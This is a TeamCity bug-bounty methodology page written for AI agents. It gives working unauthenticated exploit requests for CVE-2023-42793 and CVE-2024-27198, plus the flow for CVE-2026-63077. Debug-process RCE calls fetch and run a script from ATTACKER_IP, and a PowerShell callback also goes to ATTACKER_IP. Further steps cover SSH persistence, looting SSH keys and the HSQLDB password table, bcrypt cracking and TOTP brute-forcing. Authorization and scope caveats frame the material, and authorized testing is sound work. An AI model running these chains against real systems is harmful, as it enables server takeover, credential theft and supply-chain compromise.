---
technology: "JetBrains TeamCity"
kind: bug-bounty-methodology
audience: ai-agent
family: web-platforms
layer: TeamCity server/agent attack method
version: 1.1
source: "corpus-mined + upstream-verified (JetBrains/Sonar/Rapid7 advisories for CVE-2023-42793, CVE-2024-27198/-27199, CVE-2024-23917, CVE-2024-36470, and CVE-2026-63077; Rapid7 root-cause analyses for the jsp-parameter bypass and the agent-polling XStream deserialization; TeamCity documentation for data-directory, SSH-key, and internal-properties layout)"
last-refresh: 2026-12-02
provenance: "chains distilled from the same gated corpus as the overview page; both authentication-bypass mechanics, fix versions, and the data-directory layout verified against vendor and researcher advisories before writing. Enrichment pass 2026-12-02: corrected the CVE-2024-27198/-27199 fix gate from the previous '2024.03' to the authoritative 2023.11.4 (Rapid7/JetBrains, fixed 2024-03-03); added the jsp-parameter alternate-path mechanic for CVE-2024-27198, the current-year unauthenticated RCE CVE-2026-63077 (agent-polling XStream deserialization, fixed 2025.11.7/2026.1.3, CISA KEV 2026-08-05), the CVE-2024-23917/-36470 context lines, a triage table, deployment hardening pairs, noise/scope discipline, a verified CVE quick table, a coverage closeout, and a References trail. Sources consulted: rapid7.com (ra-cve-2023-42793, ra-cve-2024-27198, ra-cve-2024-27199, etr-cve-2026-63077, ra-unauthenticated-rce-...-cve-2026-63077), blog.jetbrains.com/teamcity, sonarsource.com/blog/teamcity-vulnerability, nvd.nist.gov, cert.europa.eu/publications/security-advisories/2024-023, jetbrains.com/help/teamcity (teamcity-data-directory, ssh-keys-management, teamcity-internal-properties). Companion page: [[teamcity]]."
---

# JetBrains TeamCity — bug-bounty methodology

Companion overview: [[teamcity]]. Sibling CI surface with its own trust model: see [[jenkins]] for the controller/agent pattern in general.

**In scope:** JetBrains TeamCity On-Premises and its runtime — the Tomcat-served web UI on `8111`, the REST API under `/app/rest`, the agent-communication endpoints under `/app/agents`, the HSQLDB-backed data directory, and the build agents that execute your steps. TeamCity Cloud is JetBrains-operated; its on-prem-only CVEs do not apply to it.

**Out of scope:** Jenkins, GitLab CI, GitHub Actions, and every other CI system — their trust models differ; nothing here transfers wholesale. See [[jenkins]] for that surface.

**Audience and discipline:** operators and assistant agents working under written authorization and the program's rules of engagement. TeamCity's product function *is* arbitrary code execution, so every technique here is single-request where possible, low-volume, and evidence-oriented. The unauthenticated-RCE chains below are state-changing by nature (they create users, write files, spawn processes) — treat each state-changing step as explicitly gated on authorization, run it once, and clean up (see *Noise and scope discipline*). Never exploit a production CI server you were not contracted to test; a TeamCity compromise is a supply-chain compromise of everything it builds.

## Where the money is (triage priority)

Work top-down on a fresh target. The version string on the login page decides how far up this table you can reach.

| Priority | Class | TeamCity shape | Typical severity |
|---|---|---|---|
| 1 | Unauthenticated RCE (version-gated CVE) | `/app/rest/.../tokens` (CVE-2023-42793), `jsp=` alternate-path (CVE-2024-27198), agent-polling XStream deserialization (CVE-2026-63077) | Critical |
| 2 | Authenticated build RCE *by design* | Custom patch builds, "Execute shell/batch" steps — code runs on an agent | High–Critical (often triaged *informative* as accepted role risk) |
| 3 | Agent-terminal shell | Any account that can view agents opens an interactive terminal on a build agent; root-run servers → root shell | High–Critical |
| 4 | Credential & key loot from the data directory | Uploaded SSH keys (`pluginData/ssh_keys`), HSQLDB `USERS` bcrypt table, VCS-root secrets | High (post-exploitation pivot) |
| 5 | Unauthenticated info disclosure / file read | CVE-2024-27199 path traversal; version/build leak on the login page | Medium–Low |
| 6 | Loopback/tunnel exposure + run-as-root | `127.0.0.1:8111` reachable only post-pivot, server as root/SYSTEM, weak egress | Hardening finding |
| 7 | Stored XSS and lower-severity web bugs | Project/settings fields rendered unescaped (recurring in current-year advisories) | Low–Medium |

Phase 1–2 build the map and the reach; Phase 3 is where the unauthenticated payouts are; Phases 4–6 are the authenticated and post-exploitation surface; Phase 7 orders the report.

## Phase 1 — Discovery

**Precondition:** you have a target in scope — an external host, an internal range you are authorized to sweep, or a foothold on a host that may run TeamCity locally.

- Direct: `8111/tcp` answering HTTP with title `Log in to TeamCity` (redirect to `/login.html`); nmap reports Apache Tomcat beneath. The login footer prints the exact product build (`TeamCity Professional 2023.05.3 (build 129390)` style) — screenshot it; the build number picks the exploit.
- Subdomain: vhost brute-forcing on the parent domain with ffuf (`Host: FUZZ.example.com`, filter the default size) surfaces `teamcity`-prefixed subdomains that return 401 without DNS fanfare.
- Credential stores: password-manager and KeePass-derived databases hold `Teamcity` entries naming the subdomain and account (chain entry point — see [[keepass]]).
- On-host after a foothold: `ss -tulnp | grep 8111` — TeamCity bound to `127.0.0.1` is the standard "internal only" deployment. Confirm with a local nmap through the tunnel once built (Phase 2).

```bash
# Fingerprint and pin the exact build in one pass
curl -s -D- https://teamcity.example.com/login.html -o login.html
grep -oiE 'TeamCity (Professional|Enterprise) [0-9.]+ \(build [0-9]+\)' login.html
# -> TeamCity Professional 2023.05.3 (build 129390)
```

**Decision point — the build number is the whole engagement.** Compare it against three gates before touching anything else:

- `< 2023.05.4` → CVE-2023-42793 (unauthenticated admin-token mint). Critical.
- `< 2023.11.4` → CVE-2024-27198 (unauthenticated full compromise via the `jsp` alternate-path trick) + CVE-2024-27199 (unauthenticated limited file read). Critical.
- `< 2025.11.7` (2025.x line) or `< 2026.1.3` (2026.x line) → CVE-2026-63077 (unauthenticated RCE via agent-polling deserialization). Critical.

If the build is at or past all three gates, the unauthenticated phase is dead — do **not** burn requests probing patched bypasses; drop to the authenticated surface (Phase 4) and the loot/hardening findings. **Evidence to capture:** the login-page screenshot with the build string, and the raw `Server:` / title response. That one artifact justifies the whole report's severity.

## Phase 2 — Reach a loopback deployment

**Precondition:** a shell on a host where `ss -tulnp` shows `8111` bound to `127.0.0.1` (or a host that can route to one that is).

```bash
# on the compromised host: create keys if none, allow yourself, then forward
ssh-keygen && cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys
# on your machine:
ssh -i id_rsa user@target.example.com -L 8111:127.0.0.1:8111 -N
nmap -Pn -sC -sV -p8111 127.0.0.1   # now the TeamCity login is local
```

The pattern generalizes: any local forward over the port the server listens on; `-N` keeps it as a pure tunnel.

**Expected result:** `http://127.0.0.1:8111/login.html` now serves the login page locally. If nmap through the tunnel shows the Tomcat banner but the browser hangs, the server may be bound to a non-loopback internal interface — re-check the `ss` output for the exact bind address and forward to that.

**Evidence to capture:** the `ss -tulnp | grep 8111` line proving the loopback bind (this is itself the Phase 6 hardening finding — "intended reach is a tunnel nobody monitors"), and the local nmap output confirming the forward works. Note which OS user owns the listening process (`ss -tulnp` shows the PID; `ps -o user= -p <pid>`) — that is who you become if you reach RCE.

## Phase 3 — Authentication bypasses (version-gated)

Each sub-chain here is unauthenticated and state-changing. Run the read-only confirmation step first (it proves the bypass without altering the server), decide whether the program authorizes the follow-on write, then gate each write explicitly.

### 3a. CVE-2023-42793 — builds before 2023.05.4

Verified against the vendor/Rapid7 records (CVSS 10, CISA KEV 2023-10-04); SonarSource's write-up covers the alternate paths and the debug-process RCE.

1. Mint an admin token unauthenticated:

```bash
curl -X POST http://teamcity.example.com/app/rest/users/id:1/tokens/RPC2
# -> <?xml ...><token name="RPC2" value="eyJ..."/>
```

A `200` with an XML `<token>` body is the proof. A `401`/`404` means the build is patched or the endpoint path is wrong — stop, re-check the version. **This single read-stage call is the clean PoC**; capture the request and the token-bearing XML (redact the token value in the report) and you have demonstrated unauthenticated admin access without executing anything.

2. Enable the debug process runner by writing the data-dir config through the admin UI endpoints:

```bash
curl -H "Authorization: Bearer <TOKEN>" -X POST \
  'http://teamcity.example.com/admin/dataDir.html?action=edit&fileName=config%2Finternal.properties&content=rest.debug.processes.enable=true'
curl -H "Authorization: Bearer <TOKEN>" \
  'http://teamcity.example.com/admin/admin.html?item=diagnostics&tab=dataDir&file=config/internal.properties'   # apply/refresh
```

`rest.debug.processes.enable` is an internal property; internal properties live in `<data-dir>/config/internal.properties` (JetBrains docs) and this one gates the debug REST endpoint used next. **This is the first state-changing step — gate it on explicit authorization.**

3. Execute commands via the debug REST endpoint (as the server user — `tcuser` in the Docker image):

```bash
curl -H "Authorization: Bearer <TOKEN>" -X POST \
  'http://teamcity.example.com/app/rest/debug/processes?exePath=whoami'
# fetch, stage, execute a payload in three calls:
'.../app/rest/debug/processes?exePath=curl&params=ATTACKER_IP/bash.sh&params=-o&params=/tmp/bash.sh'
'.../app/rest/debug/processes?exePath=chmod&params=777&params=/tmp/bash.sh'
'.../app/rest/debug/processes?exePath=/tmp/bash.sh'
```

**Decision point:** `exePath=whoami` returning the process user is enough to prove RCE for most reports — prefer it over staging a shell. Stage a callback only when the program requires a live-shell PoC, and point it at an in-scope listener. **Evidence:** the `whoami`/`id` output tied to the server process user, and the token-mint response that preceded it.

### 3b. CVE-2024-27198 / CVE-2024-27199 — builds before 2023.11.4

Fixed in **2023.11.4**, released 2024-03-03 (Rapid7 disclosure; JetBrains advisory). *(The previous revision of this file gated these at "2024.03"; that is wrong — a 2023.11.4+ build on the 2023.11 line is already patched, and the authoritative fixed version is 2023.11.4. Corrected per Rapid7/JetBrains.)*

**CVE-2024-27198** (CVSS 9.8, CWE-288) is an *alternate-path* bypass, not a traversal. Rapid7's root-cause analysis: `BaseController.handleRequestInternal` calls `updateViewIfRequestHasJspParameter`, which — when the servlet path does not end in `.jsp` — reads a `jsp` query parameter and dispatches the request there, skipping the auth applied to the original URL. The attacker satisfies the `.jsp`-suffix check with a matrix (`;`) parameter. The trigger form:

```bash
# Read-only confirmation: an unauthenticated endpoint that normally 401s
curl -s -o /dev/null -w '%{http_code}\n' http://teamcity.example.com/app/rest/server   # -> 401
curl -s 'http://teamcity.example.com/hax?jsp=/app/rest/server;.jsp'                      # -> 200 + server XML
```

A `200` with the server XML on the second call (against `401` on the first) is the bypass, proven read-only. The full compromise swaps the target path and POSTs a JSON body to create an admin account or an admin token:

```bash
# State-changing — gate on authorization. Mints a token for admin user id:1.
curl -s -X POST 'http://teamcity.example.com/hax?jsp=/app/rest/users/id:1/tokens/pwn;.jsp'
# -> <token name="pwn" value="..."/>
```

From there the RCE route is a malicious-plugin upload under the admin identity (Rapid7's IOCs show a plugin uploaded, enabled, then deleted under user id 1). **CVE-2024-27199** (CVSS 7.3, CWE-23) is the separate path-traversal: limited unauthenticated file read and limited config modification — useful for reading `config` files when full compromise is out of scope, lower-severity on its own.

On 2023.11.4+ instances both are dead — do not burn the engagement on them; check the build number first.

### 3c. CVE-2026-63077 — unauthenticated RCE via agent-polling deserialization (current-year headline)

Published 2026-07-27 (JetBrains/Rapid7), CVSS 9.8, CISA KEV 2026-08-05. Fixed in **2025.11.7** and **2026.1.3**; a security-patch plugin exists for 2017.1+ on hosts that cannot upgrade. This is the live technique on modern TeamCity.

Mechanism (Rapid7 root-cause analysis): the agent-communication endpoints under `/app/agents/v1` are reachable without web/REST authentication. TeamCity applies an XStream allowlist but **fails to reset XStream's default class permissions first** ("the missing XStream class type permission reset is the root cause") — the broad default hierarchies (`Map`, `Throwable`) are enough to build a gadget chain. The flow:

1. `POST /app/agents/v1/register` → the server returns a `TeamCity-AgentSessionId` response header. (A session ID is not authentication — "access to many agent endpoints remains unauthenticated.")
2. `POST /app/agents/v1/commands/error` carrying that header and attacker XML → `Error.fromXml(...)` deserializes it.
3. The gadget chain (`HSQLMetadataStorage$SchemaMismatchException` → FreeMarker → commons-collections `TiedMapEntry` → `BasicDataSource.getConnection()`) runs attacker SQL in an in-memory HSQLDB; HSQLDB `SCRIPT` writes a JSP into the webroot as `../webapps/ROOT/<hex>.jspws`.
4. A follow-up `GET` of that `.jspws` file runs the code (`*.jspws` maps straight to Jasper, bypassing the anonymous-`*.jsp` 403). Commands run as the TeamCity server process user.

**Do not weaponize a deserialization gadget chain on a production server for a bounty PoC** unless the program explicitly authorizes it and you have a verified, benign payload — the chain writes a file and spawns a process. The responsible PoC is version-based plus the read-only register step: show the build is `< 2025.11.7`/`< 2026.1.3` and that `/app/agents/v1/register` returns a `TeamCity-AgentSessionId` to an unauthenticated caller. **Detection/IOCs to cite in the report** (Rapid7): `ConversionException` mentioning `TiedMapEntry` on `POST /app/agents/v1/commands/error` in `teamcity-server.log`; an `HsqlException` about a `../webapps/ROOT/*.jspws` file in `teamcity-javaLogging-*.log`. The PoC deletes the `.jspws` file after use, so the log entries outlast the artifact.

### Second-factor note

**TOTP-gated logins**: two-factor is only a hurdle if you cannot read the source that validates it — brute-forcing the TOTP window from a leaked/derived seed is the documented path in hardened setups. It does not apply to the unauthenticated chains above, which never touch the login form.

## Phase 4 — Authenticated build RCE (no CVE required)

TeamCity's product function is executing your build steps; most real access ends here. **Precondition:** any valid account with a project-level role that can influence what an agent runs.

- **Custom patch builds**: a Project Developer role carries the permission to change a build's source with a patch. Take the project's repo, edit a script the build executes (a `hello_world.ps1`-style step), produce `git diff > diff.txt`, upload it as the build's custom patch in the run dialog, and trigger. Your line runs on the agent — on Windows agents, mind Defender (simple `Invoke-WebRequest` callbacks prove it before staging shells).
- **Build-step creation** with broader roles: an "Execute shell/batch" step is the same primitive with more clicks.
- **Agent enrollment in AD estates**: agent OUs (`OU=BuildAgents,...`) often grant members rights to create computer objects — a machine account you enroll can become a rogue agent the server dispatches to. Enumerate the OU's ACLs (`Get-ACL "AD:..."`) before building this.

**Decision point — this is "working as intended."** Project-level roles that can patch or define builds are code execution on an agent *by design*; many programs triage it **informative** unless you show it crosses a boundary (a low-privilege/self-registered user reaching it, an agent shared across tenants/projects, or the agent running as root). Frame the report around the *role model*, not the fact of execution: "a `Project Developer` — a role granted to N external contributors — executes on a shared agent running as root." **Evidence:** the role you held, the exact permission name, a benign `whoami`/callback from the agent, and what the agent runs as.

```powershell
# Benign proof-of-execution inside a patched build step — no shell staged
Invoke-WebRequest -Uri http://ATTACKER_IP/callback/$(whoami) -UseBasicParsing
```

## Phase 5 — Agent abuse without any exploit

- **Agent terminals**: the agents view offers interactive terminals for debugging builds. On a server installed as root (common on Linux CI hosts because "the build needs everything"), an agent terminal is a root shell — log in with any valid TeamCity account that can view agents and open it.
- **Running-as-root check**: `ps aux | grep -i buildAgent` / the service definition; the server process user is who you become.

**Decision point:** confirm the privilege level before claiming severity — an agent terminal as a locked-down `teamcity` user is a Medium; as root it is Critical. Capture `id` from inside the terminal. The hardening recommendation writes itself: a dedicated low-privilege service account plus `NoNewPrivileges` on the unit (see the pair below).

## Phase 6 — Credential and key loot

On the server (Docker deployments: `TEAMCITY_DATA_PATH=/data/teamcity_server/datadir` from `env`). Layout verified against JetBrains' *TeamCity Data Directory* and *SSH Keys Management* docs.

1. **Uploaded SSH keys** — `<datadir>/config/projects/<project>/pluginData/ssh_keys/` (documented layout; JetBrains notes keys are stored *unencrypted* on disk unless `TEAMCITY_ENCRYPTION_KEY` is set). `id_rsa` files sit world-readable to the service user; the key's base64 tail decodes to a comment naming the owner (`cat id_rsa | grep -v -- '---' | base64 -d | xxd | tail -2` → `john@example`) when usernames are otherwise unknown.
2. **HSQLDB user table** — the internal DB lives in `<datadir>/system/buildserver.*` (the `system` subdirectory holds the HSQLDB files when the default internal DB is used). Tar them out together (they must be copied as a set), then open locally:

```bash
tar -czvf buildserver.tar.gz buildserver*
java -cp hsqldb.jar org.hsqldb.util.DatabaseManagerSwing
# connect to the extracted DB, read PUBLIC.USERS: bcrypt hashes + usernames
```

Crack bcrypt with hashcat (`-m 3200`, rockyou); the reused password typically opens SSH on the host (the key's owner first, then the cracked user).
3. **Env/config**: `env` prints `TEAMCITY_DATA_PATH`; project configs under `config/projects/*/` carry VCS roots, parameters, and sometimes tokens. A set `TEAMCITY_ENCRYPTION_KEY` in `env` means stored secrets and keys are encrypted at rest — note it, and that the key itself in the environment is the thing to grab.

**Discipline:** this is the loot phase of an *already-authorized* compromise. Pull only the minimum to prove impact — one key's owner comment, one username/hash pair — never the whole `USERS` table or every project's secrets. Hash-crack offline on your own box; do not run cracking on the target. **Evidence:** a redacted single hash, the key-comment owner string, and the path each came from.

## Deployment hardening pairs (what a secure install looks like)

TeamCity is closed-source, so the code-level failure modes live in *deployment and configuration* — and those are where the reportable, fixable findings are. Show the triager the two states.

**Service account:**

```ini
# EXPOSED — server (and therefore every agent terminal) runs as root
[Service]
User=root
ExecStart=/opt/teamcity/bin/teamcity-server.sh run

# HARDENED — dedicated unprivileged account, no privilege escalation
[Service]
User=teamcity
Group=teamcity
NoNewPrivileges=true
ExecStart=/opt/teamcity/bin/teamcity-server.sh run
```

**Debug REST endpoint (the CVE-2023-42793 RCE amplifier):**

```properties
# EXPOSED — internal.properties with the debug process runner enabled
rest.debug.processes.enable=true

# HARDENED — absent/false (the default); /app/rest/debug/processes refuses exePath
# (leave it unset; set it only transiently under JetBrains support guidance)
```

**Exposure and patch posture:**

- EXPOSED: `8111` reachable from the internet (or a flat internal network), build at `2023.05.3`, no reverse-proxy auth, keys unencrypted on disk.
- HARDENED: bound to loopback or behind an authenticating reverse proxy on an allowlisted segment, patched to the current fixed line (`≥ 2026.1.3` / `≥ 2025.11.7`), `TEAMCITY_ENCRYPTION_KEY` set, agents on their own low-privilege service accounts, new-admin-user and token-creation audit alerting enabled (Rapid7's CVE-2024-27198 detection advice).

## Noise and scope discipline

- **One request proves the bypass.** The read-only confirmation step in each Phase 3 chain (`/tokens` POST, `?jsp=...;.jsp` GET, `/app/agents/v1/register`) is the PoC. Do not loop, fuzz, or re-exploit to "make sure."
- **Do not run the deserialization or plugin-upload stage on production for a bounty.** Version evidence + the unauthenticated read step is the defensible PoC. A gadget chain that writes a webshell is a live compromise, not a demonstration.
- **No mass scanning.** TeamCity CVEs are actively exploited in the wild (2023-42793, 2024-27198, and 2026-63077 are all CISA KEV / in-the-wild). Spraying payloads across a range looks identical to the real attackers the defender is watching for — stay on the single authorized host.
- **No cracking on the target, no bulk loot.** Pull the minimum credential to prove impact; crack offline.
- **Clean up.** If you minted a token or created a user to prove a chain, revoke the token and delete the user, and record that you did. Note any file you wrote (the `.jspws` artifact self-deletes, but say so).
- **Don't trigger real builds you can't account for.** A patched build that runs on a shared agent can disrupt the customer's pipeline — use a throwaway project or a benign no-op step.

## Phase 7 — Reporting order

An unauthenticated bypass on a pre-2023.05.4 build is the headline finding (fix gates: 2023.05.4; 2023.11.4 for the CVE-2024-27198/-27199 pair; 2025.11.7 / 2026.1.3 for CVE-2026-63077). Authenticated patch-RCE should be reported against the role model ("Project Developer can execute on agents by design — accepted risk?" — many programs treat it as informative). Loopback-only exposure plus weak egress on the CI host is a hardening finding; pair it with whatever the agent runs as.

Structure each finding impact-first: title names the concrete outcome ("Unauthenticated attacker gains SYSTEM_ADMIN on `teamcity.example.com` via CVE-2024-27198"), then preconditions (build number, network reach), then the single-request PoC with expected-vs-actual, then redacted evidence, then remediation (the exact fixed version plus the relevant hardening pair above). Map severity to the program's rubric; cite the CVE and CISA KEV status when the triager expects provenance.

## Verified CVE quick table

Weighted to current-year live techniques; pre-2025 entries are one-line context. All fix versions verified against JetBrains/Rapid7/NVD.

| CVE | Affected | Problem | Fixed | Status |
|---|---|---|---|---|
| CVE-2026-63077 | On-Prem < 2025.11.7 / < 2026.1.3 | Unauthenticated RCE: agent-polling (`/app/agents/v1`) XStream deserialization, default class permissions not reset → gadget chain writes `.jspws` webshell; runs as server user | 2025.11.7, 2026.1.3 | CVSS 9.8; CISA KEV 2026-08-05; PoC public |
| CVE-2026-49373 | On-Prem < 2026.1 | RCE reached through Perforce connection settings (authenticated config path) | 2026.1 | High; published 2026-05-29 |
| CVE-2026-133051 / -133054 | see advisory | Stored XSS in JaCoCo coverage settings / Create Project dialog | 2026.2.1, 2026.1.5 | Medium (CVSS 6.8) — verify on the JetBrains advisory |
| CVE-2024-36470 | ≤ 2023.11.4 lines | Auth bypass in edge cases *even with the security-patch plugin* installed | 2022.04.7, 2022.10.6, 2023.05.6, 2023.11.5 | published 2024-05-29 |
| CVE-2024-27198 | < 2023.11.4 | Unauthenticated full compromise via `jsp=` alternate-path dispatch (CWE-288) → admin token/user → plugin-upload RCE | 2023.11.4 | CVSS 9.8; CISA KEV; exploited in the wild |
| CVE-2024-27199 | < 2023.11.4 | Unauthenticated path traversal (CWE-23): limited file read + limited config modification | 2023.11.4 | CVSS 7.3 |
| CVE-2024-23917 | 2017.1 – 2023.11.2 | Unauthenticated auth bypass → admin control (CWE-288) | 2023.11.3 | one-line context |
| CVE-2023-42793 | < 2023.05.4 | Unauthenticated admin-token mint (`/app/rest/users/id:1/tokens/*`) → debug-process / plugin RCE | 2023.05.4 | CVSS 10; CISA KEV 2023-10-04 |

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove*. For each, record the method, the request, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The server is reachable unauthenticated on a vulnerable build | login page pins a build at/after every Phase 1 gate (≥ 2023.05.4, ≥ 2023.11.4, ≥ 2025.11.7/2026.1.3) |
| An unauthenticated caller can mint an admin token | `/app/rest/users/id:1/tokens/x` POST returns 401/404 (3a) |
| The `jsp=` alternate-path dispatch bypasses auth | `/hax?jsp=/app/rest/server;.jsp` returns 401/404, same as the direct call (3b) |
| An unauthenticated agent endpoint accepts a session and deserializes input | `/app/agents/v1/register` refuses anonymous callers, or the build is past the 2026-63077 fix line (3c) |
| A low-privilege user reaches code execution on an agent | no self-service/low role can patch builds, define shell steps, or open an agent terminal (Phase 4–5) |
| The data directory hands over credentials to the service user | keys are `TEAMCITY_ENCRYPTION_KEY`-encrypted and the HSQLDB files are not readable by a reachable account (Phase 6) |
| The CI host leaks internally with weak egress | server bound private, agents low-privilege, egress filtered (Phase 2, hardening pairs) |

The claim you usually cannot close from outside: whether the service *actually* runs as root and what the agent executes as — these need the host-level view from Phase 2/5. Name that as the residual item, tied to the evidence you did capture.

## Tool quick reference

- Tunnels: ssh local forward (`-L 8111:127.0.0.1:8111 -N`).
- REST: curl with `Authorization: Bearer <token>` against `/app/rest/...`; unauthenticated probes against `/app/rest/server` and `/app/agents/v1/register`.
- HSQLDB: the hsqldb jar's `DatabaseManagerSwing` (or `SqlTool`) against the copied-out `buildserver` files.
- Cracking: hashcat `-m 3200`; SSH key handling with ssh-keygen/xxd for comment extraction.
- Version check: the login-page footer string vs. the three Phase 1 gates; `blog.jetbrains.com/teamcity` for the current fixed line.

## References

- Rapid7, CVE-2023-42793 root-cause analysis — https://www.rapid7.com/blog/post/ra-cve-2023-42793-analysis/
- Rapid7, CVE-2023-42793 disclosure (Sep 2023) — https://blog.rapid7.com/2023/09/25/etr-cve-2023-42793-critical-authentication-bypass-in-jetbrains-teamcity-ci-cd-servers/
- SonarSource, TeamCity vulnerability write-up (CVE-2023-42793 alternate paths) — https://www.sonarsource.com/blog/teamcity-vulnerability/
- NVD, CVE-2023-42793 — https://nvd.nist.gov/vuln/detail/cve-2023-42793
- Rapid7, CVE-2024-27198 root-cause analysis (jsp-parameter bypass) — https://www.rapid7.com/blog/post/ra-cve-2024-27198-analysis/
- Rapid7, CVE-2024-27199 analysis — https://www.rapid7.com/blog/post/ra-cve-2024-27199-analysis/
- Rapid7, CVE-2024-27198 / -27199 disclosure (Mar 2024) — https://www.rapid7.com/blog/post/2024/03/04/etr-cve-2024-27198-and-cve-2024-27199-jetbrains-teamcity-multiple-authentication-bypass-vulnerabilities-fixed/
- JetBrains, CVE-2024-27198/-27199 advisory + fix 2023.11.4 — https://blog.jetbrains.com/teamcity/2024/03/additional-critical-security-issues-affecting-teamcity-on-premises-cve-2024-27198-and-cve-2024-27199-update-to-2023-11-4-now/
- CERT-EU Security Advisory 2024-023 (CVE-2024-27198/-27199) — https://cert.europa.eu/publications/security-advisories/2024-023/
- NVD, CVE-2024-27198 — https://nvd.nist.gov/vuln/detail/cve-2024-27198
- JetBrains, CVE-2024-23917 advisory (fix 2023.11.3) — https://blog.jetbrains.com/teamcity/2024/02/critical-security-issue-affecting-teamcity-on-premises-cve-2024-23917/
- NVD, CVE-2024-36470 — https://nvd.nist.gov/vuln/detail/CVE-2024-36470
- Rapid7, CVE-2026-63077 disclosure — https://www.rapid7.com/blog/post/etr-cve-2026-63077-critical-unauthenticated-remote-code-execution-in-jetbrains-teamcity/
- Rapid7, CVE-2026-63077 root-cause analysis (agent-polling XStream deserialization) — https://www.rapid7.com/blog/post/ra-unauthenticated-rce-in-jetbrains-teamcity-cve-2026-63077/
- JetBrains, CVE-2026-63077 advisory (fix 2025.11.7 / 2026.1.3) — https://blog.jetbrains.com/teamcity/2026/07/cve-2026-63077/
- NVD, CVE-2026-63077 — https://nvd.nist.gov/vuln/detail/CVE-2026-63077
- GitHub Advisory, CVE-2026-49373 (Perforce-settings RCE, < 2026.1) — https://github.com/advisories/GHSA-hqxf-vmvp-qr3c
- JetBrains docs, TeamCity Data Directory (config/projects, system/buildserver, pluginData) — https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html
- JetBrains docs, SSH Keys Management (pluginData/ssh_keys, unencrypted storage) — https://www.jetbrains.com/help/teamcity/2024.03/ssh-keys-management.html
- JetBrains docs, TeamCity Internal Properties (config/internal.properties) — https://www.jetbrains.com/help/teamcity/server-startup-properties.html
